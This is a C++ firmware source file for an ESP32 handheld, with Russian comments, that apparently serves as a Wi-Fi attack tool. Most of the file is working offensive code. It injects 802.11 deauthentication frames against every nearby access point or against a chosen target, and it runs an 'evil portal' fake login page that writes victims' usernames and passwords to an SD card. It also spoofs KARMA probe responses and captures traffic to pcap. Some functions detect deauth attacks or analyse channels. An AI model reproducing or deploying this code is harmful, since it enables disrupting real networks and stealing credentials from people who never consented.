// Блок WIFI (встроенное радио ESP32 — общее с BT; BLE из Wi-Fi пути НЕ трогать).
// Канон скана: sync, hidden, 300 мс/канал (120 -> таймаут scanComplete по core
// 2.0.17), scanDelete перед стартом. Инъекция/снифф — атакующие функции,
// смена режимов радио — только отсюда. Смена канала инжекции: ПЕРЕЗАПУСК AP на
// канале цели (softAP ch-аргумент), esp_wifi_set_channel в чистом AP не
// применяется — урок v2.0.3.
// Функции v0.5.0: SCAN (список AP на экране), DEAUTH SPAM (все AP, ротация),
// DEAUTH TARGET (выбор цели энкодером), evil portal (AP+DNS+web),
// сниффер EAPOL → SD (/handshakes/<SSID>_<bssid>.pcap).
#pragma once
#include <WiFi.h>
#include "esp_wifi.h"
#include "esp_wifi_types.h"
#include <DNSServer.h>
#include <WebServer.h>
#include "core.h"
#include "b_gfx.h"
#include "b_sd.h"

static bool wfOk = false;
static char wfVerdict[8] = "--";
static bool wfBusy = false;

// Кэш результатов скана: один скан на все функции (UI, деаут, HS-имена).
#define WF_AP_MAX 16
struct ApInfo { uint8_t bssid[6]; char ssid[33]; int ch; int rssi; };
static ApInfo s_aps[WF_AP_MAX];
static int s_apN = 0;

static bool wfReady() { return wfOk; }

static void wfInit() {
  WiFi.mode(WIFI_STA);
  // ВАЖНО: mode() делает только esp_wifi_init + set_mode; esp_wifi_start()
  // ядро откладывает до scan/softAP. BT-контроллер при включении вызывает
  // coex_enable (coexist.a), которая в висячем состоянии (wifi not started)
  // даёт abort() в coex_core_enable — крачился весь BLE-тракт (v0.11.1,
  // backtrace: esp_bt_controller_enable(bt.c:1725) -> coex_enable -> abort).
  // Явный старт драйвера до любого BLE: coex готова.
  if (esp_wifi_start() != ESP_OK) logf("[wf] esp_wifi_start FAIL");
  // ЗАПРЕТ setSleep(false): coex_core_condition_check требует WiFi modem
  // sleep ПРИ включённом BT — со строкой assert "Should enable WiFi modem
  // sleep when both WiFi and Bluetooth are enabled" и abort(). setSleep(false)
  // из ранних версий (урок: Wi-Fi без BT) ронял прошивку на старте BLE.
  // Модем-сон включён по умолчанию — не трогаем.
  wfOk = true;
  snprintf(wfVerdict, sizeof wfVerdict, "OK");
}

// Единая точка скана: заполняет s_aps, закрывает async-скан. Возвращает число AP.
static int wfScanList(bool hidden) {
  WiFi.scanDelete();
  // Сигнатура core 2.0.17 (WiFiScan.h:34): (async, show_hidden, passive,
  // max_ms_per_chan, channel, ssid, bssid). 300 мс/канал.
  int n = WiFi.scanNetworks(false, hidden, false, 300); // sync, 300ms/chan
  s_apN = n < 0 ? 0 : (n > WF_AP_MAX ? WF_AP_MAX : n);
  for (int i = 0; i < s_apN; i++) {
    memcpy(s_aps[i].bssid, WiFi.BSSID(i), 6);
    WiFi.SSID(i).toCharArray(s_aps[i].ssid, 33);
    s_aps[i].ch = WiFi.channel(i);
    s_aps[i].rssi = WiFi.RSSI(i);
  }
  WiFi.scanDelete();
  return s_apN;
}

static void wfSelftest() {
  gfxHeader("TEST WIFI");
  uint32_t t0 = millis();
  int n = wfScanList(true);
  uint32_t ms = millis() - t0;
  gfxRow(n >= 0 && ms < 20000, "1 scan n=%d %lums", n, ms);
  for (int i = 0; i < n && i < 4; i++)
    gfxRow(true, "  %-14s c%02d %4d", s_aps[i].ssid, s_aps[i].ch, s_aps[i].rssi);
  wfOk = (n >= 0 && ms < 20000);
  snprintf(wfVerdict, sizeof wfVerdict, wfOk ? "OK" : "FAIL");
}

// Стоп работающей функции = ТОЛЬКО долгое удержание (400 мс), сразу при
// удержании. Клик во время работы игнорируется: случайное нажатие не роняет
// запущенный процесс, и не нужно «сначала нажать, потом жать снова».
static bool wfStopRequested() {
  int ev = enc.poll();
  enc.ticks();
  return ev == 2;
}
static void wfBeginBusy() { wfBusy = true; enc.poll(); }
static void wfEndBusy()   { wfBusy = false; }

// UI списка AP: ОДНА запись на экран (карточка), крупный шрифт.
// y: 0 заголовок+i/n (font1), 10 иконка wifi x2 (32 px), 44 SSID (font2, до
// 20 симв.), 62 BSSID/канал/RSSI (font1), 72 подсказка. Перерисовка только
// при смене выбора.
// Вход: title, hint. Выход: -1 = выход (long, или клик при clickExit),
// иначе индекс выбранного AP (клик).
static int wfApListUi(const char* title, const char* hint, bool clickExit) {
  int n = s_apN, sel = 0, drawn = -1;
  for (;;) {
    if (drawn != sel) {          // полный экран только при СМЕНЕ выбора
      gfxClearScreen();
      tft.setTextFont(1);
      tft.setTextColor(TFT_CYAN);
      tft.setCursor(0, 0);
      if (n == 0) tft.printf("%s  0/0", title);
      else tft.printf("%s  %d/%d", title, sel + 1, n);
      gfxIcon(IC_WIFI, (160 - 32) / 2, 10, 2, TFT_CYAN);
      if (n == 0) {
        tft.setTextColor(TFT_SILVER);
        tft.setCursor(0, 44);
        tft.print("no nets (scan fail?)");
      } else {
        ApInfo& a = s_aps[sel];
        tft.setTextFont(2);
        tft.setTextColor(TFT_YELLOW);
        char ss[21]; snprintf(ss, sizeof ss, "%s", a.ssid);  // 20 симв. font2
        int w = tft.textWidth(ss);
        tft.setCursor(w > 160 ? 0 : (160 - w) / 2, 44);
        tft.print(ss);
        tft.setTextFont(1);
        tft.setTextColor(TFT_WHITE);
        char d[40];
        snprintf(d, sizeof d, "%02X:%02X:%02X:%02X:%02X:%02X c%d %d",
                 a.bssid[0], a.bssid[1], a.bssid[2], a.bssid[3], a.bssid[4],
                 a.bssid[5], a.ch, a.rssi);
        w = tft.textWidth(d);
        tft.setCursor(w > 160 ? 0 : (160 - w) / 2, 62);
        tft.print(d);
      }
      tft.setTextFont(1);
      tft.setTextColor(TFT_SILVER);
      tft.setCursor(0, 72);
      tft.print(hint);
      drawn = sel;
    }
    int d = enc.ticks();
    int ev = enc.poll();
    if (n > 0 && d) sel = ((sel + d) % n + n) % n;
    if (ev == 2) return -1;
    if (ev == 1 && (clickExit || n == 0)) return -1;
    if (ev == 1 && !clickExit) return sel;
    delay(20);
  }
}

// ---------- 1. SCAN: список сетей на экране ----------
static void wfScanView() {
  gfxHeader("WIFI SCAN");
  gfxNote("scanning...");
  wfScanList(true);
  wfApListUi("AP SCAN", "turn=sel click=exit", true);
}

// ---------- 2/3. Deauth: ротор по AP и цель по выбору ----------
static uint8_t s_deauthFrame[26];
// Sequence counter всех инъекций: во фреймах с нулевым seq станции могут
// отбрасывать дубликаты (802.11 replay check по seq+frag на TID). Marauder
// использует статичный 0xF0FF — здесь честный ротатор.
static uint16_t s_seq = 0;
static int8_t s_seqMode = -1; // -1 = не калиброван, 0 = en_sys_seq false, 1 = true
static bool injectFrame(uint8_t* f, int len) {
  uint16_t s = s_seq++;
  // Seq Control (octets 22-23, LE): 4 бита frag, 12 бит seq
  f[22] = (uint8_t)((s & 0x0F) << 4);
  f[23] = (uint8_t)(s >> 4);
  // ESP-IDF: после setup драйвера en_sys_seq=false может возвращать
  // ESP_ERR_WIFI_ARG; Marauder работает с false на WIFI_IF_AP. Калибровка
  // на первом кадре: пробуем false, при отказе true, режим запоминаем.
  for (int t = 0; t < 2; t++) {
    bool mode = (s_seqMode < 0) ? (bool)t : (bool)s_seqMode;
    if (esp_wifi_80211_tx(WIFI_IF_AP, f, len, mode) == ESP_OK) {
      if (s_seqMode < 0) { s_seqMode = t; logf("[inj] en_sys_seq=%d", t); }
      return true;
    }
  }
  return false;
}
// dst = nullptr → broadcast (всех клиентов AP), иначе targeted по станции.
static void buildDeauthTo(const uint8_t* bssid, const uint8_t* dst) {
  memset(s_deauthFrame, 0, sizeof s_deauthFrame);
  s_deauthFrame[0] = 0xC0; s_deauthFrame[1] = 0x00;         // Deauth, rev 0
  s_deauthFrame[2] = 0x3A; s_deauthFrame[3] = 0x01;         // duration (как Marauder)
  if (dst) memcpy(s_deauthFrame + 4, dst, 6);                // addr1 = станция
  else     memset(s_deauthFrame + 4, 0xFF, 6);               // addr1 broadcast
  memcpy(s_deauthFrame + 10, bssid, 6);                      // addr2 = source AP
  memcpy(s_deauthFrame + 16, bssid, 6);                      // addr3 = bssid
  s_deauthFrame[24] = 0x02; s_deauthFrame[25] = 0x00;        // reason: leaving
}
static void buildDeauth(const uint8_t* bssid) { buildDeauthTo(bssid, nullptr); }

// Инъекция идёт с WIFI_IF_AP; канал инжекции = канал AP: старт AP на канале
// цели (ap_config.ap.channel — единственный применяемый путь в чистом AP).
static int s_apChCur = -1;
static void wfApOff() { WiFi.softAPdisconnect(true); s_apChCur = -1; }
static void wfApOnCh(int ch) {
  // Перезапуск AP = ~80 мс. При роторе по AP одной волны часто канал тот же —
  // кэш исключает лишние перезапуски (деаут-спам/beacon-list ускоряются).
  if (ch == s_apChCur) return;
  wfApOff();
  WiFi.softAP("ONI-mgmt", nullptr, ch, 0, 10);
  delay(80);
  s_apChCur = ch;
}
// Строка статуса поверх графической области (y=64, font1)
static void wfSpamPrintf(const char* fmt, ...) {
  va_list ap;
  va_start(ap, fmt);
  char b[48]; vsnprintf(b, sizeof b, fmt, ap); va_end(ap);
  gfxStatus("%s", b);
}

static void wfDeauthSpam() {
  gfxHeader("DEAUTH SPAM ALL");
  gfxNote("scan...");
  int n = wfScanList(true);
  gfxRow(n > 0, "%d aps, rot long=stop", n);
  if (n <= 0) return;
  wfBeginBusy();
  long sent = 0;
  int i = 0;
  while (wfBusy && !wfStopRequested()) {
    ApInfo& a = s_aps[i % n];
    wfApOnCh(a.ch);
    buildDeauth(a.bssid);
    for (int k = 0; k < 16 && wfBusy && !wfStopRequested(); k++) {
      if (injectFrame(s_deauthFrame, 26)) sent++;
      delay(2);
    }
    wfSpamPrintf("AP %d/%d c%02d sent=%ld", i % n + 1, n, a.ch, sent);
    i++;
  }
  wfApOff();
  wfEndBusy();
  logf("[deauth] rot stopped sent=%ld", sent);
}

static void wfDeauthTarget() {
  gfxHeader("DEAUTH TARGET");
  gfxNote("scan...");
  wfScanList(true);
  int idx = wfApListUi("DEAUTH TARGET", "turn=sel click=run long=back", false);
  if (idx < 0) return;
  ApInfo& a = s_aps[idx];
  gfxHeader("DEAUTH TARGET");
  gfxRow(true, "%-15s c%02d %4d", a.ssid, a.ch, a.rssi);
  gfxNote("inj AP on target ch long=stop");
  wfApOnCh(a.ch);
  buildDeauth(a.bssid);
  wfBeginBusy();
  long sent = 0;
  while (wfBusy && !wfStopRequested()) {
    for (int k = 0; k < 32; k++) {
      if (injectFrame(s_deauthFrame, 26)) sent++;
      delay(2);
    }
    wfSpamPrintf("sent=%ld ch%d", sent, a.ch);
  }
  wfApOff();
  wfEndBusy();
  logf("[deauth] target '%s' stopped sent=%ld", a.ssid, sent);
}

// ---------- 4. Evil portal (AP + captive redirect) ----------
static DNSServer s_dns;
static WebServer* s_web = nullptr;
static const char* PORTAL_SSID = "Free Wi-Fi ONI";
static const char* REDIRECT_URL = "http://192.168.4.1/portal";

static void wfPortalPage() {
  String h = "<!DOCTYPE html><html><head><meta charset=utf-8>"
             "<meta name=viewport content='width=device-width,initial-scale=1'>"
             "<title>Wi-Fi login</title></head><body style='font-family:sans-serif;padding:16px'>"
             "<h3>Network activation</h3>"
             "<form method=post action=/login>"
             "<input name=user placeholder='user' style='width:100%;padding:8px'><br><br>"
             "<input name=pass type=password placeholder='code' style='width:100%;padding:8px'><br><br>"
             "<button style='padding:8px 24px'>Connect</button></form></body></html>";
  s_web->send(200, "text/html; charset=utf-8", h);
}

static void wfPortalHandler() {
  // Любая captive-detector страница => 302 на портал
  s_web->sendHeader("Location", REDIRECT_URL, true);
  s_web->send(302, "text/plain", "redirect");
}

static void wfEvilPortal() {
  gfxHeader("WIFI EVIL PORTAL");
  WiFi.scanDelete();
  WiFi.softAP(PORTAL_SSID);
  delay(200);
  IPAddress ip = WiFi.softAPIP();
  s_dns.start(53, "*", ip);
  // Чистый WebServer на каждую сессию: повторная регистрация хендлеров на
  // живом объекте удваивала бы обработку /login (дубли логов).
  if (s_web) { s_web->close(); delete s_web; }
  s_web = new WebServer(80);
  s_web->on("/generate_204", wfPortalHandler);   // Android
  s_web->on("/hotspot-detect.html", wfPortalHandler); // iOS
  s_web->on("/library.js", wfPortalHandler);     // iOS captive check
  s_web->on("/portal", wfPortalPage);
  s_web->on("/login", HTTP_POST, []() {
    String u = s_web->arg("user"), p = s_web->arg("pass");
    logf("[portal] login user='%s' pass='%s'", u.c_str(), p.c_str());
    if (sdBeginWork()) {
      File f = SD.open("/logs/portal.log", FILE_APPEND);
      if (f) { f.printf("%lu user=%s pass=%s\n", millis(), u.c_str(), p.c_str()); f.close(); }
      sdEndWork();
    }
    s_web->sendHeader("Location", REDIRECT_URL, true);
    s_web->send(302, "text/plain", "ok");
  });
  s_web->onNotFound(wfPortalHandler);
  s_web->begin();
  gfxRow(true, "AP '%s'", PORTAL_SSID);
  gfxRow(true, "ip=%s dns->portal", ip.toString().c_str());
  gfxNote("key = stop");
  wfBeginBusy();
  int cli = 0;
  while (wfBusy && !wfStopRequested()) {
    s_dns.processNextRequest();
    s_web->handleClient();
    int c = WiFi.softAPgetStationNum();
    if (c > cli) logf("[portal] client connected n=%d", c);
    cli = c;
    wfSpamPrintf("clients=%d heap=%u", cli, ESP.getFreeHeap());
    delay(5);
  }
  s_web->close();
  delete s_web;
  s_web = nullptr;
  s_dns.stop();
  wfApOff();
  wfEndBusy();
  gfxNote("STOP: portal off");
}

// PCAP-слой: LINKTYPE_IEEE802_11 (105) — общий для EAPOL и Raw Capture
// Очередь promisc-кадров (общая: EAPOL-сниффер и PMKID)
#define HS_MAX_FILES 8
#define HS_Q_LEN 32
// data[160]: EAPOL M1 с PMKID на QoS-кадре = 24+2(QoS)+8(LLC)+4(ethertype)
// + EAPOL(~90) + FCS ≈ 130+ байт; PMKID-элемент — в ХВОСТЕ. Буфер 128 обрезал
// хвост → PMKID не находился, а pcap-записи были усечены (handshake не собирался).
#define HS_MAXLEN 160
struct HsPkt { uint16_t len; uint32_t ms; uint8_t bssid[6]; uint8_t data[HS_MAXLEN]; };
static volatile HsPkt s_hsQ[HS_Q_LEN];
static volatile uint8_t s_hsW = 0, s_hsR = 0;
static uint8_t s_hsBssid[HS_MAX_FILES][6];
static File s_hsFile[HS_MAX_FILES];
static int s_hsCount = 0;

static void hsWritePcapHeader(File& f) {
  // LINKTYPE_IEEE802_11 (105): full 802.11 header — читается Wireshark/tcpdump
  uint8_t gh[24] = { 0xd4,0xc3,0xb2,0xa1, 2,0,4,0, 0,0,0,0, 0,0,0,0, 0xff,0xff,0xff,0xff, 105,0,0,0 };
  f.write(gh, 24);
}
static void hsWritePcapRec(File& f, uint32_t ms, const uint8_t* d, uint16_t n) {
  uint8_t rh[16];
  uint32_t sec = ms / 1000, usec = (ms % 1000) * 1000;
  // caplen/orig_len — uint32: memcpy 4 байт из uint16_t читал 2 байта стека
  // за переменной → мусор в старших байтах длины → битый pcap.
  uint32_t n32 = n;
  memcpy(rh, &sec, 4); memcpy(rh + 4, &usec, 4);
  memcpy(rh + 8, &n32, 4); memcpy(rh + 12, &n32, 4);
  f.write(rh, 16);
  f.write(d, n);
}

// ---------- 6. Sniffer-ядро: Packet Monitor / Channel Analyzer / Probe /
// Deauth Sniff / Raw Capture→SD. Один promisc-тракт, фильтр по маске подтипов.
// Типы кадров 802.11: fc=Ftype<<2|Fsubtype<<4. Mgmt=0x00: Beacon=0x80,
// ProbeReq=0x40, ProbeResp=0x50, Deauth=0xC0, Disassoc=0xA0, Auth=0xB0,
// AssocReq=0x00, AssocResp=0x10. Data=0x08 (EAPOL — функция 5).
#define SNIF_Q_LEN 24
#define SNIF_MAXLEN 256
struct SnifPkt { uint16_t len; uint32_t ms; uint8_t ch; int8_t rssi; uint8_t data[SNIF_MAXLEN]; };
static volatile SnifPkt s_snQ[SNIF_Q_LEN];
static volatile uint8_t s_snW = 0, s_snR = 0;
static volatile uint8_t s_snMask[32]; // bitmap fc&0xFF (256 подтипов)
static void snifMask(int cnt, ...) {  // список подтипов fc&0xFF; 0 = все
  memset((void*)s_snMask, cnt ? 0 : 0xFF, 32);
  va_list ap; va_start(ap, cnt);
  for (int i = 0; i < cnt; i++) { uint8_t b = va_arg(ap, int); s_snMask[b >> 3] |= 1 << (b & 7); }
  va_end(ap);
}
static volatile uint32_t s_snPkts = 0;
static volatile uint16_t s_snChUtil[14]; // пакеты на канал (анализатор)

static void IRAM_ATTR snifRxCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  int len = p->rx_ctrl.sig_len;
  if (len < 4) return;
  uint8_t fc = p->payload[0];
  if (!(s_snMask[fc >> 3] & (1 << (fc & 7)))) return;
  uint8_t w = (s_snW + 1) % SNIF_Q_LEN;
  if (w == s_snR) return; // переполнение: дропаем, не блокируем радио
  uint16_t n = len > SNIF_MAXLEN ? SNIF_MAXLEN : len;
  memcpy((void*)s_snQ[s_snW].data, p->payload, n);
  s_snQ[s_snW].len = n;
  s_snQ[s_snW].ms = millis();
  s_snQ[s_snW].ch = p->rx_ctrl.channel;
  s_snQ[s_snW].rssi = p->rx_ctrl.rssi;
  s_snPkts++;
  if (p->rx_ctrl.channel >= 1 && p->rx_ctrl.channel <= 13)
    s_snChUtil[p->rx_ctrl.channel - 1]++;
  s_snW = w;
}

// Общая рамка сниффера: включение/хоп ch1-13/разбор очереди/стоп.
// onPkt: разбор пакета (NULL = только счётчик). hopMs: смена канала.
static void snifRun(const char* title, uint32_t hopMs,
                    void (*onPkt)(const SnifPkt&), const char* sdPath) {
  gfxHeader(title);
  File rf;
  if (sdPath) {
    if (!sdBeginWork()) { gfxNote("SD mount FAIL"); return; }
    rf = SD.open(sdPath, FILE_APPEND);
    if (!rf) { sdEndWork(); gfxNote("open FAIL"); return; }
    if (rf.size() == 0) hsWritePcapHeader(rf);
  }
  // Фиксированные зоны (рябь лечится зонами, а не частотой перерисовки):
  // 0..16 заголовок | 24..56 КРУПНЫЙ счётчик пакетов (font2 x2) |
  // 58..68 скорость/канал | 72..80 подсказка. Статус-полоса на этом экране
  // не используется.
  gfxRowAt(58, TFT_SILVER, "start...");
  tft.setTextFont(1);
  tft.setTextColor(TFT_SILVER);
  tft.setCursor(0, 72);
  tft.print("hop ch1-13 long=stop");
  s_snW = s_snR = 0; s_snPkts = 0;
  memset((void*)s_snChUtil, 0, sizeof s_snChUtil);
  esp_wifi_set_promiscuous_rx_cb(snifRxCb);
  esp_wifi_set_promiscuous(true);
  wfBeginBusy();
  uint8_t ch = 1;
  uint32_t chAt = 0, rateAt = 0, flushAt = 0;
  uint32_t ratePkts = 0;
  uint32_t shown = 0xFFFFFFFF;
  while (wfBusy && !wfStopRequested()) {
    if (millis() - chAt >= hopMs) {
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      ch = ch % 13 + 1;
      chAt = millis();
    }
    while (s_snR != s_snW) {
      SnifPkt pk;
      memcpy(&pk, (const void*)&s_snQ[s_snR], sizeof pk);
      s_snR = (s_snR + 1) % SNIF_Q_LEN;
      if (onPkt) onPkt(pk);
      if (rf) { hsWritePcapRec(rf, pk.ms, pk.data, pk.len); }
    }
    // flush по таймеру: SD-синхронизация на каждой итерации (delay(2) =>
    // ~500 Гц) съедала пропускную способность и роняла очередь (dropped
    // кадры в промискуитете). 250 мс = теряем <=250 мс буфера при сбросе.
    if (rf && millis() - flushAt >= 250) { rf.flush(); flushAt = millis(); }
    if (millis() - rateAt >= 1000) {
      ratePkts = s_snPkts - ratePkts;
      rateAt = millis();
      if (s_snPkts != shown) { gfxBig(24, 2, TFT_YELLOW, "%lu", s_snPkts); shown = s_snPkts; }
      gfxRowAt(58, TFT_SILVER, "%u p/s  ch%02d%s", ratePkts, ch, rf ? "  ->SD" : "");
    }
    delay(2);
  }
  esp_wifi_set_promiscuous(false);
  if (rf) { rf.close(); sdEndWork(); }
  wfEndBusy();
  logf("[snif] %s pkts=%lu", title, s_snPkts);
}

// Разборчики (пишут строки в строку статуса; экран 80x160 = 12 строк font1)
static void probeCb(const SnifPkt& pk) {
  // Probe Request: 24 B заголовок + 12 B fixed (timestamp/interval/cap) =>
  // tagged parameters с 36. Парсинг с 24 читал timestamp как теги (рандомный
  // скачок) -> имена ловились только случайно.
  if (pk.len < 38) return;
  for (int i = 36; i + 2 <= pk.len;) {
    uint8_t tid = pk.data[i], tlen = pk.data[i + 1];
    if (tid == 0 && tlen > 0 && i + 2 + tlen <= pk.len) {
      char ssid[34]; int n = tlen > 32 ? 32 : tlen;
      memcpy(ssid, pk.data + i + 2, n); ssid[n] = 0;
      logf("[probe] '%s' rssi=%d", ssid, pk.rssi);
      return;
    }
    i += 2 + tlen;
  }
}
// Таблица атак Deauth/Disassociation: пары (attacker addr2 -> target addr1).
#define DA_MAX 12
struct DaPair { uint8_t sa[6], da[6]; uint32_t n, t0, tLast; };
static DaPair s_daTab[DA_MAX];
static int s_daN = 0;

static void deauthCb(const SnifPkt& pk) {
  if (pk.len < 26) return;
  // Таблица атак: пара (addr2=отправитель -> addr1=цель) со счётчиком.
  // В SD писать на каждый кадр нельзя (шторм = сотни кадров/с), ведём
  // агрегат, журнал пишем один раз при остановке.
  const uint8_t* sa = pk.data + 10;
  const uint8_t* da = pk.data + 4;
  int i = 0;
  for (; i < s_daN; i++)
    if (memcmp(s_daTab[i].sa, sa, 6) == 0 && memcmp(s_daTab[i].da, da, 6) == 0) break;
  if (i == s_daN) {
    if (s_daN >= DA_MAX) return;
    memcpy(s_daTab[i].sa, sa, 6);
    memcpy(s_daTab[i].da, da, 6);
    s_daTab[i].n = 0;
    s_daTab[i].t0 = pk.ms;
    s_daN++;
  }
  s_daTab[i].n++;
  s_daTab[i].tLast = pk.ms;
  logf("[deauth!] %02X:%02X:%02X:%02X:%02X:%02X -> %02X:%02X:%02X rssi=%d",
       sa[0], sa[1], sa[2], sa[3], sa[4], sa[5], da[0], da[1], da[2], pk.rssi);
}

// Журнал атак на SD: по одной строке на пару за сессию.
static void daLogWrite() {
  if (s_daN == 0 || !sdBeginWork()) return;
  File f = SD.open("/logs/deauth.log", FILE_APPEND);
  if (f) {
    for (int i = 0; i < s_daN; i++) {
      char ln[96];
      int o = snprintf(ln, sizeof ln, "%lu:", (unsigned long)s_daTab[i].t0);
      for (int k = 0; k < 6; k++) o += snprintf(ln + o, sizeof ln - o, "%02X", s_daTab[i].sa[k]);
      ln[o++] = '>';
      for (int k = 0; k < 6; k++) o += snprintf(ln + o, sizeof ln - o, "%02X", s_daTab[i].da[k]);
      o += snprintf(ln + o, sizeof ln - o, " x%lu\n", (unsigned long)s_daTab[i].n);
      f.write((const uint8_t*)ln, o);
    }
    f.close();
  }
  sdEndWork();
}

static void wfPacketMonitor() { snifMask(0); snifRun("PKT MONITOR", 100, nullptr, nullptr); }
static void wfProbeSniff()     { snifMask(1, 0x40); snifRun("PROBE SNIFF", 150, probeCb, nullptr); }

// ---------- KARMA (probe-response спуфинг, план атаки Marauder) ----------
// Отвечаем на probe request с ТЕМ ЖЕ SSID, что ищет станция: станция видит
// сеть, которую ищет. ASSOC-тракт не подменяем: ESP-IDF AP принимает
// ассоциации только со своим SSID — честное ограничение платформы.
#define BEACON_MAX 128
static uint8_t s_kframe[BEACON_MAX];
static uint32_t s_kProbes = 0, s_kResp = 0;

static void karmaPkt(const SnifPkt& pk, const uint8_t* bssid) {
  // Probe Request: заголовок 24 B + fixed 12 B => теги с 36; src STA = addr2 (10).
  if (pk.len < 38) return;
  const uint8_t* src = pk.data + 10;
  if ((src[0] & 0xC0) == 0xC0) return; // multicast — не станция
  int ss = -1, sl = 0;
  for (int i = 36; i + 2 <= pk.len;) {
    uint8_t tid = pk.data[i], tlen = pk.data[i + 1];
    if (tid == 0) { ss = i + 2; sl = tlen; break; }
    i += 2 + tlen;
  }
  if (ss < 0 || sl == 0 || sl > 32) return; // broadcast-probe (пустой SSID) — нет цели
  s_kProbes++;
  memset(s_kframe, 0, 46 + sl);
  s_kframe[0] = 0x50; s_kframe[1] = 0x00;               // Probe Response
  s_kframe[2] = 0x2C; s_kframe[3] = 0x00;               // duration
  memcpy(s_kframe + 4, src, 6);                          // addr1 = станция
  memcpy(s_kframe + 10, bssid, 6);                       // addr2 = BSSID
  memcpy(s_kframe + 16, bssid, 6);                       // addr3 = BSSID
  uint32_t us = micros();
  memcpy(s_kframe + 24, &us, 4);                         // TSF (non-zero, см. beacon)
  s_kframe[28] = (uint8_t)(millis() / 1000);
  s_kframe[32] = 0x64; s_kframe[33] = 0x00;              // interval 100 TU
  s_kframe[34] = 0x11; s_kframe[35] = 0x00;              // caps: ESS, open (karma)
  s_kframe[36] = 0x00; s_kframe[37] = (uint8_t)sl;       // SSID = запрошенное
  memcpy(s_kframe + 38, pk.data + ss, sl);
  int i = 38 + sl;
  s_kframe[i++] = 0x01; s_kframe[i++] = 8;               // supported rates
  static const uint8_t rates[8] = { 0x82,0x84,0x8b,0x96,0x0c,0x12,0x18,0x24 };
  memcpy(s_kframe + i, rates, 8); i += 8;
  if (injectFrame(s_kframe, i)) s_kResp++;
}

static void wfKarma() {
  gfxHeader("KARMA AP");
  if (!wfOk) { gfxNote("wifi fail"); return; }
  uint8_t bssid[6];
  WiFi.macAddress(bssid);
  wfApOnCh(1);                       // канал инжекции = канал AP (урок v2.0.3)
  tft.setTextFont(1);
  tft.setTextColor(TFT_SILVER);
  tft.setCursor(0, 72);
  tft.print("hop ch1-13 long=stop");
  s_kProbes = s_kResp = 0;
  s_snW = s_snR = 0;
  snifMask(1, 0x40);                  // только Probe Request
  esp_wifi_set_promiscuous_rx_cb(snifRxCb);
  esp_wifi_set_promiscuous(true);
  wfBeginBusy();
  uint8_t ch = 1;
  uint32_t chAt = millis(), shown = 0xFFFFFFFF;
  while (wfBusy && !wfStopRequested()) {
    if (millis() - chAt >= 1500) {    // смена канала = перезапуск AP (ед. путь)
      wfApOnCh(ch);
      ch = ch % 13 + 1;
      chAt = millis();
    }
    while (s_snR != s_snW) {
      SnifPkt pk;
      memcpy(&pk, (const void*)&s_snQ[s_snR], sizeof pk);
      s_snR = (s_snR + 1) % SNIF_Q_LEN;
      karmaPkt(pk, bssid);
    }
    if (s_kResp != shown) { gfxBig(24, 2, TFT_GREEN, "%lu resp", s_kResp); shown = s_kResp; }
    gfxRowAt(58, TFT_SILVER, "probes=%lu  ch%02d", s_kProbes, s_apChCur);
    delay(2);
  }
  esp_wifi_set_promiscuous(false);
  wfApOff();
  wfEndBusy();
  char b[40];
  snprintf(b, sizeof b, "probes=%lu resp=%lu", s_kProbes, s_kResp);
  gfxNote(b);
  logf("[karma] %s", b);
}
static void wfDeauthSniff() {
  s_daN = 0;
  snifMask(2, 0xC0, 0xA0);
  snifRun("DEAUTH SNIFF", 150, deauthCb, nullptr);
  daLogWrite();                       // журнал пар за сессию: /logs/deauth.log
  char b[40]; snprintf(b, sizeof b, "pairs=%d  /logs/deauth.log", s_daN);
  gfxNote(b);
}
static void wfRawCapture() {
  char path[64];
  int i = 0;
  if (sdBeginWork()) {
    while (i < 999) { snprintf(path, sizeof path, "/wifi/captures/raw_%03d.pcap", i);
      if (!SD.exists(path)) break; i++; }
    sdEndWork();
  } else { gfxHeader("RAW CAPTURE"); gfxNote("SD mount FAIL"); return; }
  snifMask(0); snifRun("RAW CAPTURE", 60, nullptr, path);
}

// Channel Analyzer: счётчики по каналам за 10 с, гистограмма 13 каналов.
// Зоны: заголовок 0..16 | фаза замера: крупный отсчёт 24..56 + pkts 58..68;
// фаза результата: гистограмма 16..72 (2 колонки × 7 строк по 8 px) |
// подсказка 72..80. Статус-полоса не используется.
static void wfChanAnalyzer() {
  gfxHeader("CHAN ANALYZER");
  tft.setTextFont(1);
  tft.setTextColor(TFT_SILVER);
  tft.setCursor(0, 72);
  tft.print("10s count ch1-13  long=stop");
  snifMask(0);
  s_snW = s_snR = 0; s_snPkts = 0;
  memset((void*)s_snChUtil, 0, sizeof s_snChUtil);
  esp_wifi_set_promiscuous_rx_cb(snifRxCb);
  esp_wifi_set_promiscuous(true);
  wfBeginBusy();
  uint8_t ch = 1;
  uint32_t chAt = 0, t0 = millis(), shown = 0xFFFFFFFF;
  while (wfBusy && !wfStopRequested() && millis() - t0 < 10000) {
    if (millis() - chAt >= 700) {
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      ch = ch % 13 + 1;
      chAt = millis();
    }
    while (s_snR != s_snW) { s_snR = (s_snR + 1) % SNIF_Q_LEN; } // только счётчики
    uint32_t rem = 10 - (millis() - t0) / 1000;
    if (rem != shown) { gfxBig(24, 2, TFT_YELLOW, "%lus left", rem); shown = rem; }
    gfxRowAt(58, TFT_SILVER, "pkts=%lu  ch%02d", s_snPkts, ch);
    delay(2);
  }
  esp_wifi_set_promiscuous(false);
  wfEndBusy();
  uint16_t mx = 1;
  for (int i = 0; i < 13; i++) if (s_snChUtil[i] > mx) mx = s_snChUtil[i];
  // 13 каналов в 2 колонки по 7 строк (шаг 8 px, y=16..72). Бар = 6 симв.
  tft.fillRect(0, 16, 160, 56, TFT_BLACK);
  tft.setTextFont(1);
  for (int i = 0; i < 13; i++) {
    int col = i / 7, row = i % 7;
    int w = (int)((uint32_t)s_snChUtil[i] * 6 / mx);
    int x = col * 80;
    int y = 16 + row * 8;
    tft.fillRect(x, y, 80, 8, TFT_BLACK);
    tft.setCursor(x, y);
    tft.setTextColor(TFT_CYAN);
    tft.printf("%2d%4u", i + 1, s_snChUtil[i]);
    tft.setTextColor(TFT_YELLOW);
    for (int k = 0; k < w; k++) tft.print('#');
  }
  logf("[chanutil] %u", s_snPkts);
  for (int i = 0; i < 13; i++) logf("  ch%-2d %u", i + 1, s_snChUtil[i]);
}

// ---------- 6b. Сбор станций (для targeted deauth) ----------
